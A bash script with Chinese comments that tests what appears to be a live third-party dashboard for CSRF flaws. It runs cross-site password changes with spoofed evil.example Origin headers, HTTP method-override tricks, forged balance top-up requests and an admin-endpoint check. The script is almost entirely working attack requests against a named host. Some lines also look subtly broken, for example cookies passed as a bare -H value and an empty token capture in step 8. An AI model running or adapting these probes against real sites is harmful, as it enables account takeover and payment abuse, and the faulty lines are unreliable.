#!/usr/bin/env bash
# Tools Share 面板 —— CSRF / CORS / Cookie 属性 判定脚本（只用自建一次性账号）
# 前置：零凭据；curl 8.x；全程 --noproxy '*' 直连
# 用法：改 H 后 bash 本脚本；每步的输出都要看，别跳过对照

H='https://dash.cbshs.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
TS=$(date +%s%3N)
U="kbcsrf${TS}"          # 本次自建用户名
P='Abcd1234'             # 初始口令（自建）
NP='KbFresh1'            # 改密后的新口令
J="cj_${TS}.txt"

c(){ curl -sk --noproxy '*' -A "$UA" "$@"; }

echo "===== 1) 注册（零验证码 / 零邮箱验证）"
c -c "$J" -X POST "$H/api/account/register?ts=$TS" \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"$U\",\"password\":\"$P\",\"email\":\"$U@mailinator.com\"}" ; echo

echo "===== 2) 登录 + 抓 Set-Cookie（判据：无 HttpOnly、无 SameSite）"
c -c "$J" -D - -o /dev/null \
  "$H/api/account/login?username=$U&password=$P&ts=$(date +%s%3N)" | grep -i '^set-cookie'

TOK=$(awk '$6=="GMITM_token"{print $7}' "$J")
UNAME=$(awk '$6=="GMITM_uname"{print $7}' "$J")
CK="GMITM_token=${TOK}; GMITM_uname=${UNAME}"
echo "cookie header = $CK"

echo
echo "===== 3) 跨站改密：服务端零来源校验（Content-Type: text/plain，简单类型）"
echo "      判据：200 {\"c\":0}，且必须用新口令/旧口令双 oracle 复核，不能只看 c:0"
c -X PUT "$H/api/account/profile" \
  -H "$CK" -H 'Content-Type: text/plain' \
  -H 'Origin: https://evil.example' \
  -H 'Sec-Fetch-Site: cross-site' -H 'Sec-Fetch-Mode: cors' -H 'Sec-Fetch-Dest: empty' \
  -H 'Referer: https://evil.example/pwn.html' \
  -d "{\"oldPassword\":\"WRONGX\",\"newPassword\":\"$NP\"}" ; echo

echo "-- 新口令登录（应 200 c:0）"
c -X GET "$H/api/account/login?username=$U&password=$NP&ts=$(date +%s%3N)" ; echo
echo "-- 原口令登录（应 500 用户名或密码错误）"
c -X GET "$H/api/account/login?username=$U&password=$P&ts=$(date +%s%3N)" ; echo

echo
echo "===== 4) 预检：后端是否配了 CORS（这一步决定「能否被浏览器跨站利用」）"
echo "      判据：200 但 body {\"c\":404,\"msg\":\"not found\"}，且响应头无任何 Access-Control-Allow-*"
c -X OPTIONS "$H/api/account/profile" \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: PUT' \
  -H 'Access-Control-Request-Headers: content-type' -D - ; echo

echo
echo "===== 5) 方法矩阵：改密是否只能由真正的 PUT 触发"
for m in POST PATCH GET; do
  echo "-- $m /api/account/profile"
  c -X "$m" "$H/api/account/profile" -H "$CK" -H 'Content-Type: text/plain' \
    -d '{"oldPassword":"WRONGX","newPassword":"Slip333"}' ; echo
done
echo "-- POST ?_method=PUT"
c -X POST "$H/api/account/profile?_method=PUT" -H "$CK" -H 'Content-Type: text/plain' \
  -d '{"oldPassword":"WRONGX","newPassword":"Slip333"}' ; echo
echo "-- POST body _method=PUT"
c -X POST "$H/api/account/profile" -H "$CK" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '_method=PUT&oldPassword=WRONGX&newPassword=Slip333' ; echo
echo "-- POST X-HTTP-Method-Override: PUT"
c -X POST "$H/api/account/profile" -H "$CK" -H 'Content-Type: text/plain' \
  -H 'X-HTTP-Method-Override: PUT' \
  -d '{"oldPassword":"WRONGX","newPassword":"Slip333"}' ; echo

echo
echo "===== 6) 真实可跨站触发的写面：POST + 简单 Content-Type 无预检"
echo "      判据：两种形态都 200 {\"c\":0,...,\"type\":\"PreTopup\",\"createAt\":...}，且 createAt 递增"
for ct in 'application/x-www-form-urlencoded' 'text/plain'; do
  echo "-- Content-Type: $ct"
  c -X POST "$H/api/balance/topup?amount=20&method=alipay&desc=csrfprobe" \
    -H "$CK" -H "Content-Type: $ct" \
    -H 'Origin: https://evil.example' -H 'Sec-Fetch-Site: cross-site' ; echo
  sleep 2
done

echo
echo "===== 7) 改密后旧会话立即失效（强可检测信号，压低定级）"
echo "-- 用改密前那个 token 打 balance/status，期望 401 Token 无效或过期"
c "$H/api/balance/status?wallet=Main" -H "$CK" ; echo

echo
echo "===== 8) 角色门对照（即使改密链成立也只是接管账号，非直接提权）"
NP_TOK=$(c -c /dev/null -X GET "$H/api/account/login?username=$U&password=$NP&ts=$(date +%s%3N)" -D - -o /dev/null >/dev/null; echo)
c "$H/api/account/admin/users" -H "GMITM_token=${TOK}; GMITM_uname=${UNAME}" ; echo